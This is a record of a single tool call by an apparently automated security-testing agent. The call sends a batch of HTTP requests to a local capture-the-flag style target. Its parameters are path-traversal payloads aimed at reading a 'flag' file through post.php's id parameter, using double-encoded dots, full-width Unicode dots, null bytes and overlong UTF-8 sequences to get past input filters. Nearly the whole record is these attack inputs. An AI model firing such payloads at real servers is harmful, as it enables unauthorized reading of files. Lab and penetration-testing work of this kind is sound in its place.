# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 测试双重编码点号、全角点号、null字节三个绕过变体，观察响应是否偏离基线","directly_call_identifier":"postphp_encoding_bypass_and_nullbyte","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32798","concurrent":5,"max-body-size":8192,"paths":"post.php?id=EternalBlue%252e%252e\npost.php?id=EternalBlue%252e%252e%252fflag\npost.php?id=%252e%252e%252f%252e%252e%252fflag\npost.php?id=EternalBlue%ef%bc%8e%ef%bc%8e\npost.php?id=%ef%bc%8e%ef%bc%8e%ef%bc%8f%ef%bc%8e%ef%bc%8e%ef%bc%8fflag\npost.php?id=ScriptKiddie%00\npost.php?id=ScriptKiddie-v2%00\npost.php?id=%c0%ae%c0%ae/%c0%ae%c0%ae/flag","timeout":10}}
```

